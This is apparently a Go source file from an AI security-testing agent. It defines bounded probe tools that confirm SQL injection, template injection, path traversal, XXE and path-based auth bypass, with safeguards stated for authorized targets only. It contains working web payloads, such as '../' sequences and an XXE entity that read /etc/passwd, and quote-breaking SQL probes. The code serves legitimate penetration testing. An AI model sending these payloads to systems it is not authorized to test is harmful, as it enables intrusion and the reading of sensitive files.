package agent

// Deterministic verify_* confirmation tools, distilled from Xalgorix's
// verifier design (Apache-2.0): a bounded baseline/control/probe request
// sequence renders a verdict from marker evidence, instead of asking the
// model to eyeball raw responses. These are confirmation tools, not
// scanners — the worker calls one only after a live signal identifies the
// entry point, and only against authorized targets. Marker-level proof
// only: no data extraction, no state change. csrf (state change), xss
// (needs a browser), oob (callback infrastructure) and timing (jitter)
// are deliberately not implemented; see docs/FUSION-SOURCES.md.
//
// Requests go through the worker's recording proxy when one is wired
// (SetVerifyProxy, injected by worker.execute with the same context URL
// WebFetch uses) so traffic is recorded and bindable via
// bind_finding_traffic. Without a proxy they dial direct through
// netguard.Transport(), the control plane's SSRF policy for direct dials.

import (
	"context"
	"crypto/rand"
	"crypto/tls"
	"crypto/x509"
	"encoding/json"
	"fmt"
	"io"
	"math/big"
	"net/http"
	"net/url"
	"os"
	"regexp"
	"strings"
	"time"

	"github.com/Autumn-27/artex/internal/httpidentity"
	"github.com/Autumn-27/artex/internal/netguard"
	actool "github.com/Autumn-27/norma/tool"
)

const (
	verifyMaxRequests  = 6
	verifyReqTimeout   = 15 * time.Second
	verifyMaxBodyBytes = 256 << 10
)

// SetVerifyProxy wires the recording-proxy context URL (and its CA cert
// path) that verify_* requests must traverse. Called by worker.execute
// once the proxy address is resolved; empty proxy = direct via netguard.
func (t *ToolSet) SetVerifyProxy(proxyAddr, caCert string) {
	t.verifyProxy = proxyAddr
	t.verifyCACert = caCert
}

func (t *ToolSet) verifyClient() *http.Client {
	// Redirects are never followed: verify_authbypass must observe the
	// deny redirect itself, and for the marker tools a redirect body is
	// not proof. The Location header is reported instead.
	client := &http.Client{
		Timeout: verifyReqTimeout,
		CheckRedirect: func(*http.Request, []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}
	if t.verifyProxy == "" {
		client.Transport = netguard.Transport()
		return client
	}
	pu, err := url.Parse(t.verifyProxy)
	if err != nil {
		client.Transport = netguard.Transport()
		return client
	}
	tr := &http.Transport{Proxy: http.ProxyURL(pu)}
	if t.verifyCACert != "" {
		if pem, err := os.ReadFile(t.verifyCACert); err == nil {
			pool, err := x509.SystemCertPool()
			if err != nil || pool == nil {
				pool = x509.NewCertPool()
			}
			if pool.AppendCertsFromPEM(pem) {
				tr.TLSClientConfig = &tls.Config{RootCAs: pool}
			}
		}
	}
	client.Transport = tr
	return client
}

type verifyInput struct {
	URL     string            `json:"url"`
	Param   string            `json:"param"`
	Value   string            `json:"value"`
	Method  string            `json:"method"`
	Headers map[string]string `json:"headers"`
	Cookies string            `json:"cookies"`
}

type verifyReqSpec struct {
	Label       string
	Method      string
	URL         string
	Body        string
	ContentType string
	// StripAuth drops Cookie/Authorization even when the caller passed
	// them (verify_authbypass is unauthenticated by definition).
	StripAuth bool
}

type verifyReqResult struct {
	Label     string `json:"label"`
	Method    string `json:"method"`
	URL       string `json:"url"`
	Status    int    `json:"status,omitempty"`
	Location  string `json:"location,omitempty"`
	BodyBytes int    `json:"body_bytes,omitempty"`
	MarkerHit bool   `json:"marker_hit"`
	Marker    string `json:"marker,omitempty"`
	Snippet   string `json:"snippet,omitempty"`
	Error     string `json:"error,omitempty"`

	body string `json:"-"`
}

var verifySecretRe = regexp.MustCompile(`(?i)(password|passwd|secret|token|api[_-]?key|authorization|cookie)(\s*[:=]\s*)\S+`)

// verifySnippet returns a short window around the marker with secret-looking
// assignments masked. Evidence stays marker-context only, never bulk body.
func verifySnippet(body, marker string) string {
	if marker == "" {
		return ""
	}
	i := strings.Index(body, marker)
	if i < 0 {
		return ""
	}
	lo := max(0, i-80)
	hi := min(len(body), i+len(marker)+80)
	s := strings.Join(strings.Fields(body[lo:hi]), " ")
	return verifySecretRe.ReplaceAllString(s, "$1$2***")
}

// runVerifySeq executes the bounded sequence and annotates marker hits.
// markerFn returns the matched marker text ("" = no hit) for a body.
func (t *ToolSet) runVerifySeq(ctx context.Context, in verifyInput, specs []verifyReqSpec, markerFn func(string) string) []verifyReqResult {
	if len(specs) > verifyMaxRequests {
		specs = specs[:verifyMaxRequests]
	}
	client := t.verifyClient()
	out := make([]verifyReqResult, 0, len(specs))
	for _, spec := range specs {
		res := verifyReqResult{Label: spec.Label, Method: spec.Method, URL: spec.URL}
		reqCtx, cancel := context.WithTimeout(ctx, verifyReqTimeout)
		var bodyReader io.Reader
		if spec.Body != "" {
			bodyReader = strings.NewReader(spec.Body)
		}
		req, err := http.NewRequestWithContext(reqCtx, spec.Method, spec.URL, bodyReader)
		if err != nil {
			res.Error = err.Error()
			cancel()
			out = append(out, res)
			continue
		}
		httpidentity.Apply(req)
		for k, v := range in.Headers {
			if strings.EqualFold(k, "Host") || strings.EqualFold(k, "Content-Length") {
				continue
			}
			if spec.StripAuth && (strings.EqualFold(k, "Cookie") || strings.EqualFold(k, "Authorization")) {
				continue
			}
			req.Header.Set(k, v)
		}
		if in.Cookies != "" && !spec.StripAuth {
			req.Header.Set("Cookie", in.Cookies)
		}
		if spec.ContentType != "" {
			req.Header.Set("Content-Type", spec.ContentType)
		}
		resp, err := client.Do(req)
		if err != nil {
			res.Error = err.Error()
			cancel()
			out = append(out, res)
			continue
		}
		raw, _ := io.ReadAll(io.LimitReader(resp.Body, verifyMaxBodyBytes))
		resp.Body.Close()
		cancel()
		res.Status = resp.StatusCode
		res.Location = resp.Header.Get("Location")
		res.BodyBytes = len(raw)
		res.body = string(raw)
		if markerFn != nil {
			if m := markerFn(res.body); m != "" {
				res.MarkerHit = true
				res.Marker = m
				res.Snippet = verifySnippet(res.body, m)
			}
		}
		out = append(out, res)
	}
	return out
}

func verifyVerdict(tool, verdict, evidence string, in verifyInput, reqs []verifyReqResult) (actool.Result, error) {
	next := ""
	switch verdict {
	case "confirmed":
		next = "标记级证明成立。用 report_finding 上报（传 intent_id），evidence 引用本工具的请求序列与标记；流量已走记录代理时用 traffic_search 找到对应请求并 bind_finding_traffic 绑定。不要继续提取数据。"
	case "not_confirmed":
		next = "本序列未证明。用 record_fact 记录否定结论（入口、序列、为何未成立）；不要把该信号当已确认漏洞上报。换入口或换方法前先有新信号。"
	default:
		next = "证据不足以判定。先排除环境问题（目标可达、登录态、入口是否仍活），或换独立方法复核；不要按 confirmed 上报。"
	}
	return jsonResult(map[string]any{
		"tool": tool, "verdict": verdict, "target": in.URL, "param": in.Param,
		"requests": reqs, "evidence": evidence, "next_step": next,
	})
}

// paramSpec builds one request carrying value in in.Param (query for GET,
// form body for POST), preserving the URL's other query parameters.
func paramSpec(label string, in verifyInput, value string) (verifyReqSpec, error) {
	u, err := url.Parse(in.URL)
	if err != nil || u.Scheme == "" || u.Host == "" {
		return verifyReqSpec{}, fmt.Errorf("url 不合法: %s", in.URL)
	}
	method := strings.ToUpper(strings.TrimSpace(in.Method))
	if method == "" {
		method = http.MethodGet
	}
	if method != http.MethodGet && method != http.MethodPost {
		return verifyReqSpec{}, fmt.Errorf("method 只支持 GET/POST: %s", in.Method)
	}
	spec := verifyReqSpec{Label: label, Method: method}
	if method == http.MethodGet {
		q := u.Query()
		q.Set(in.Param, value)
		u.RawQuery = q.Encode()
		spec.URL = u.String()
		return spec, nil
	}
	form := url.Values{}
	form.Set(in.Param, value)
	spec.URL = u.String()
	spec.Body = form.Encode()
	spec.ContentType = "application/x-www-form-urlencoded"
	return spec, nil
}

func parseVerifyInput(raw json.RawMessage, needParam bool) (verifyInput, error) {
	var in verifyInput
	if err := json.Unmarshal(raw, &in); err != nil {
		return in, fmt.Errorf("参数解析失败: %w", err)
	}
	in.URL = strings.TrimSpace(in.URL)
	in.Param = strings.TrimSpace(in.Param)
	if in.URL == "" {
		return in, fmt.Errorf("url 必填")
	}
	if needParam && in.Param == "" {
		return in, fmt.Errorf("param 必填（要注入的参数名）")
	}
	return in, nil
}

func verifySchema(needParam bool) map[string]any {
	props := map[string]any{
		"url":     str("目标 URL（已授权目标；先有信号再用，本工具是确认不是扫描）"),
		"method":  str("GET（默认，参数进 query）或 POST（参数进 form body）"),
		"headers": map[string]any{"type": "object", "description": "可选透传请求头（如 Authorization），登录态可用它或 cookies", "additionalProperties": map[string]any{"type": "string"}},
		"cookies": str("可选 Cookie 头原文（登录态透传）"),
	}
	required := []string{"url"}
	if needParam {
		props["param"] = str("要注入的参数名")
		props["value"] = str("参数的 benign 基线值（不填用工具默认值）")
		required = append(required, "param")
	}
	return obj(props, required...)
}

const verifyDescPrefix = "【确定性确认工具·仅授权目标】先有信号（报错/反射/可疑入口）再用它确认，不是扫描器，不要拿它扫站。请求走记录代理留痕。"

func (t *ToolSet) verifyTools() []actool.CoreTool {
	return []actool.CoreTool{
		t.verifySQLi(), t.verifySSTI(), t.verifyPathTraversal(),
		t.verifyXXE(), t.verifyAuthBypass(),
	}
}

// --- verify_sqli ---

var sqliSignatures = []*regexp.Regexp{
	regexp.MustCompile(`(?i)you have an error in your sql syntax`),
	regexp.MustCompile(`(?i)warning:\s*mysql_`),
	regexp.MustCompile(`(?i)mysql server version for the right syntax`),
	regexp.MustCompile(`(?i)postgresql.*\berror\b|pg_query\(\)|syntax error at or near`),
	regexp.MustCompile(`(?i)sqlite3::|sqlite3\.operationalerror|unrecognized token`),
	regexp.MustCompile(`(?i)\bora-\d{5}\b|quoted string not properly terminated`),
	regexp.MustCompile(`(?i)microsoft ole db.*sql server|unclosed quotation mark|sqlserver jdbc`),
	regexp.MustCompile(`(?i)syntax error.*sql|sql syntax.*error`),
}

func sqliMarker(body string) string {
	for _, re := range sqliSignatures {
		if m := re.FindString(body); m != "" {
			return m
		}
	}
	return ""
}

func (t *ToolSet) verifySQLi() actool.CoreTool {
	return writeTool("verify_sqli",
		verifyDescPrefix+"SQL 注入报错确认：baseline / 单引号 / 双引号三请求，DBMS 错误签名只出现在破损请求而不在 baseline 才 confirmed。只证明注入点，不提取数据。",
		verifySchema(true),
		func(ctx context.Context, raw json.RawMessage) (actool.Result, error) {
			in, err := parseVerifyInput(raw, true)
			if err != nil {
				return actool.Errorf(err.Error()), nil
			}
			base := in.Value
			if base == "" {
				base = "1"
			}
			var specs []verifyReqSpec
			for _, s := range []struct{ label, value string }{
				{"baseline", base}, {"single_quote", base + "'"}, {"double_quote", base + `"`},
			} {
				spec, err := paramSpec(s.label, in, s.value)
				if err != nil {
					return actool.Errorf(err.Error()), nil
				}
				specs = append(specs, spec)
			}
			reqs := t.runVerifySeq(ctx, in, specs, sqliMarker)
			switch {
			case reqs[0].Error != "":
				return verifyVerdict("verify_sqli", "inconclusive", "baseline 请求失败，无法对照: "+reqs[0].Error, in, reqs)
			case reqs[0].MarkerHit:
				return verifyVerdict("verify_sqli", "inconclusive", "baseline 本身含 DBMS 错误签名，标记无区分度", in, reqs)
			case reqs[1].MarkerHit || reqs[2].MarkerHit:
				hit := reqs[1]
				if !hit.MarkerHit {
					hit = reqs[2]
				}
				return verifyVerdict("verify_sqli", "confirmed",
					fmt.Sprintf("%s 请求出现 DBMS 错误签名 %q，baseline 无", hit.Label, hit.Marker), in, reqs)
			case reqs[1].Error != "" && reqs[2].Error != "":
				return verifyVerdict("verify_sqli", "inconclusive", "两个破损请求都失败，无法判定", in, reqs)
			default:
				return verifyVerdict("verify_sqli", "not_confirmed", "破损请求未出现 DBMS 错误签名（可能已参数化，或为盲注需其他方法）", in, reqs)
			}
		})
}

// --- verify_ssti ---

func randOperand() int {
	n, err := rand.Int(rand.Reader, big.NewInt(900))
	if err != nil {
		return 137
	}
	return int(n.Int64()) + 100
}

func (t *ToolSet) verifySSTI() actool.CoreTool {
	return writeTool("verify_ssti",
		verifyDescPrefix+"服务端模板注入确认：随机 a、b，{{a*b}}/${a*b}/#{a*b} 三语法探针，乘积只出现在探针响应而不在 baseline/control 才 confirmed。",
		verifySchema(true),
		func(ctx context.Context, raw json.RawMessage) (actool.Result, error) {
			in, err := parseVerifyInput(raw, true)
			if err != nil {
				return actool.Errorf(err.Error()), nil
			}
			base := in.Value
			if base == "" {
				base = "test"
			}
			a, b := randOperand(), randOperand()
			product := fmt.Sprintf("%d", a*b)
			expr := fmt.Sprintf("%d*%d", a, b)
			var specs []verifyReqSpec
			for _, s := range []struct{ label, value string }{
				{"baseline", base},
				{"control", base + expr}, // plain text, no template syntax
				{"probe_braces", base + "{{" + expr + "}}"},
				{"probe_dollar", base + "${" + expr + "}"},
				{"probe_hash", base + "#{" + expr + "}"},
			} {
				spec, err := paramSpec(s.label, in, s.value)
				if err != nil {
					return actool.Errorf(err.Error()), nil
				}
				specs = append(specs, spec)
			}
			reqs := t.runVerifySeq(ctx, in, specs, func(body string) string {
				if strings.Contains(body, product) {
					return product
				}
				return ""
			})
			switch {
			case reqs[0].Error != "":
				return verifyVerdict("verify_ssti", "inconclusive", "baseline 请求失败，无法对照: "+reqs[0].Error, in, reqs)
			case reqs[0].MarkerHit || reqs[1].MarkerHit:
				return verifyVerdict("verify_ssti", "inconclusive",
					fmt.Sprintf("乘积 %s 已出现在 baseline/control，标记无区分度", product), in, reqs)
			}
			for _, r := range reqs[2:] {
				if r.MarkerHit {
					return verifyVerdict("verify_ssti", "confirmed",
						fmt.Sprintf("%s 探针被求值：%s=%s 出现在响应，baseline/control 无", r.Label, expr, product), in, reqs)
				}
			}
			return verifyVerdict("verify_ssti", "not_confirmed",
				fmt.Sprintf("三语法探针均未求值出 %s（可能已转义，或为其他模板语法）", product), in, reqs)
		})
}

// --- verify_path_traversal ---

var passwdMarkerRe = regexp.MustCompile(`root:[^:\n]*:0:0:`)

func passwdMarker(body string) string { return passwdMarkerRe.FindString(body) }

func (t *ToolSet) verifyPathTraversal() actool.CoreTool {
	return writeTool("verify_path_traversal",
		verifyDescPrefix+"路径穿越确认：benign control + ../ 序列探针，/etc/passwd 的 root:…:0:0: 标记只出现在探针才 confirmed。只读标记行，不批量读文件。",
		verifySchema(true),
		func(ctx context.Context, raw json.RawMessage) (actool.Result, error) {
			in, err := parseVerifyInput(raw, true)
			if err != nil {
				return actool.Errorf(err.Error()), nil
			}
			base := in.Value
			if base == "" {
				base = "index.html"
			}
			var specs []verifyReqSpec
			for _, s := range []struct{ label, value string }{
				{"control", base},
				{"probe_dotdot", "../../../../../../etc/passwd"},
				{"probe_encoded", "..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd"},
			} {
				spec, err := paramSpec(s.label, in, s.value)
				if err != nil {
					return actool.Errorf(err.Error()), nil
				}
				specs = append(specs, spec)
			}
			reqs := t.runVerifySeq(ctx, in, specs, passwdMarker)
			switch {
			case reqs[0].Error != "":
				return verifyVerdict("verify_path_traversal", "inconclusive", "control 请求失败，无法对照: "+reqs[0].Error, in, reqs)
			case reqs[0].MarkerHit:
				return verifyVerdict("verify_path_traversal", "inconclusive", "control 本身含 passwd 标记，标记无区分度", in, reqs)
			case reqs[1].MarkerHit || reqs[2].MarkerHit:
				hit := reqs[1]
				if !hit.MarkerHit {
					hit = reqs[2]
				}
				return verifyVerdict("verify_path_traversal", "confirmed",
					fmt.Sprintf("%s 探针返回 /etc/passwd 标记 %q，control 无", hit.Label, hit.Marker), in, reqs)
			default:
				return verifyVerdict("verify_path_traversal", "not_confirmed", "探针未返回 passwd 标记（可能已做路径规范化/白名单）", in, reqs)
			}
		})
}

// --- verify_xxe ---

func (t *ToolSet) verifyXXE() actool.CoreTool {
	return writeTool("verify_xxe",
		verifyDescPrefix+"XXE 确认：POST XML，benign 内部实体 baseline + 不存在文件 control + file:///etc/passwd 探针两次，文件标记在两次探针稳定出现且 controls 无才 confirmed。只读标记，不外带。",
		verifySchema(false),
		func(ctx context.Context, raw json.RawMessage) (actool.Result, error) {
			in, err := parseVerifyInput(raw, false)
			if err != nil {
				return actool.Errorf(err.Error()), nil
			}
			benign := fmt.Sprintf("artex-verify-%d", randOperand()*1000+randOperand())
			xmlBody := func(entity string) string {
				return `<?xml version="1.0" encoding="UTF-8"?>` +
					`<!DOCTYPE root [<!ENTITY xxe ` + entity + `>]><root>&xxe;</root>`
			}
			specs := []verifyReqSpec{
				{Label: "baseline_benign_entity", Method: http.MethodPost, URL: in.URL,
					Body: xmlBody(`"` + benign + `"`), ContentType: "application/xml"},
				{Label: "control_missing_file", Method: http.MethodPost, URL: in.URL,
					Body: xmlBody(`SYSTEM "file:///nonexistent-artex-verify-` + benign + `"`), ContentType: "application/xml"},
				{Label: "probe_passwd_1", Method: http.MethodPost, URL: in.URL,
					Body: xmlBody(`SYSTEM "file:///etc/passwd"`), ContentType: "application/xml"},
				{Label: "probe_passwd_2", Method: http.MethodPost, URL: in.URL,
					Body: xmlBody(`SYSTEM "file:///etc/passwd"`), ContentType: "application/xml"},
			}
			reqs := t.runVerifySeq(ctx, in, specs, passwdMarker)
			benignExpanded := strings.Contains(reqs[0].body, benign)
			switch {
			case reqs[0].Error != "":
				return verifyVerdict("verify_xxe", "inconclusive", "baseline 请求失败，无法对照: "+reqs[0].Error, in, reqs)
			case reqs[0].MarkerHit || reqs[1].MarkerHit:
				return verifyVerdict("verify_xxe", "inconclusive", "control 已含 passwd 标记，标记无区分度", in, reqs)
			case reqs[2].MarkerHit && reqs[3].MarkerHit:
				return verifyVerdict("verify_xxe", "confirmed",
					"两次 file:///etc/passwd 探针均返回 passwd 标记，benign/missing-file controls 无", in, reqs)
			case reqs[2].MarkerHit != reqs[3].MarkerHit:
				return verifyVerdict("verify_xxe", "inconclusive", "两次探针结果不一致（间歇/缓存），需独立复核", in, reqs)
			case !benignExpanded:
				return verifyVerdict("verify_xxe", "inconclusive",
					"benign 内部实体未展开，无法区分解析器禁用实体与外部实体被拦", in, reqs)
			default:
				return verifyVerdict("verify_xxe", "not_confirmed",
					"内部实体可展开但外部文件实体未返回标记（外部实体已被禁用）", in, reqs)
			}
		})
}

// --- verify_authbypass ---

func authDenied(r verifyReqResult) bool {
	if r.Status == http.StatusUnauthorized || r.Status == http.StatusForbidden {
		return true
	}
	if r.Status >= 300 && r.Status < 400 {
		loc := strings.ToLower(r.Location)
		return strings.Contains(loc, "login") || strings.Contains(loc, "auth") || strings.Contains(loc, "signin")
	}
	return false
}

func (t *ToolSet) verifyAuthBypass() actool.CoreTool {
	return writeTool("verify_authbypass",
		verifyDescPrefix+"路径形态认证绕过确认：canonical 路径未认证 baseline 须先被拒（401/403/登录跳转），再试大小写/百分号编码/尾斜杠/分号/双斜杠变体，deny→allow 且 body 与 denied baseline 明显不同才 confirmed。baseline 本身可达则 inconclusive。始终未认证请求（忽略传入的 cookies/headers 凭据）。",
		verifySchema(false),
		func(ctx context.Context, raw json.RawMessage) (actool.Result, error) {
			in, err := parseVerifyInput(raw, false)
			if err != nil {
				return actool.Errorf(err.Error()), nil
			}
			u, err := url.Parse(in.URL)
			if err != nil || u.Scheme == "" || u.Host == "" || u.Path == "" || u.Path == "/" {
				return actool.Errorf("url 须是受保护资源的完整路径，如 https://target/admin/users"), nil
			}
			variant := func(label, path string) verifyReqSpec {
				v := *u
				v.Path = path
				v.RawPath = ""
				if strings.Contains(path, "%") {
					// Keep the percent-encoding on the wire exactly as written.
					v.RawPath = path
					if dec, err := url.PathUnescape(path); err == nil {
						v.Path = dec
					}
				}
				return verifyReqSpec{Label: label, Method: http.MethodGet, URL: v.String(), StripAuth: true}
			}
			upper := strings.ToUpper(u.Path)
			encoded := u.Path
			if i := strings.IndexFunc(u.Path, func(r rune) bool {
				return (r >= 'a' && r <= 'z') || (r >= 'A' && r <= 'Z')
			}); i >= 0 {
				encoded = u.Path[:i] + fmt.Sprintf("%%%02x", u.Path[i]) + u.Path[i+1:]
			}
			specs := []verifyReqSpec{
				variant("baseline_canonical", u.Path),
				variant("variant_uppercase", upper),
				variant("variant_percent_encoded", encoded),
				variant("variant_trailing_slash", strings.TrimSuffix(u.Path, "/")+"/"),
				variant("variant_semicolon", u.Path+";"),
				variant("variant_double_slash", "/"+strings.TrimPrefix(u.Path, "/")),
			}
			// variant_double_slash above equals canonical for single-slash
			// paths; make it a real double slash after the first segment.
			if i := strings.Index(u.Path[1:], "/"); i >= 0 {
				specs[5] = variant("variant_double_slash", u.Path[:i+2]+"/"+u.Path[i+2:])
			} else {
				specs[5] = variant("variant_double_slash", "//"+strings.TrimPrefix(u.Path, "/"))
			}
			reqs := t.runVerifySeq(ctx, in, specs, nil)
			base := reqs[0]
			switch {
			case base.Error != "":
				return verifyVerdict("verify_authbypass", "inconclusive", "baseline 请求失败，无法对照: "+base.Error, in, reqs)
			case !authDenied(base):
				return verifyVerdict("verify_authbypass", "inconclusive",
					fmt.Sprintf("canonical 路径未认证 baseline 未被拒（status=%d），无从证明绕过；先确认该路径确实受保护", base.Status), in, reqs)
			}
			for _, r := range reqs[1:] {
				if r.Error != "" || r.Status < 200 || r.Status >= 300 {
					continue
				}
				// deny→allow is not enough: a 200 login page is still a deny.
				// Require the body to differ materially from the denied one.
				lenDiff := float64(absInt(r.BodyBytes-base.BodyBytes)) / float64(max(1, base.BodyBytes))
				if r.body != base.body && (lenDiff > 0.1 || !strings.Contains(strings.ToLower(r.body), "login")) {
					return verifyVerdict("verify_authbypass", "confirmed",
						fmt.Sprintf("%s 变体未认证返回 %d 且 body 与 denied baseline（%d）明显不同，canonical 被拒", r.Label, r.Status, base.Status), in, reqs)
				}
			}
			return verifyVerdict("verify_authbypass", "not_confirmed",
				"五种路径变体均未出现 deny→allow（或 200 body 与 denied baseline 无实质差异）", in, reqs)
		})
}

func absInt(n int) int {
	if n < 0 {
		return -n
	}
	return n
}
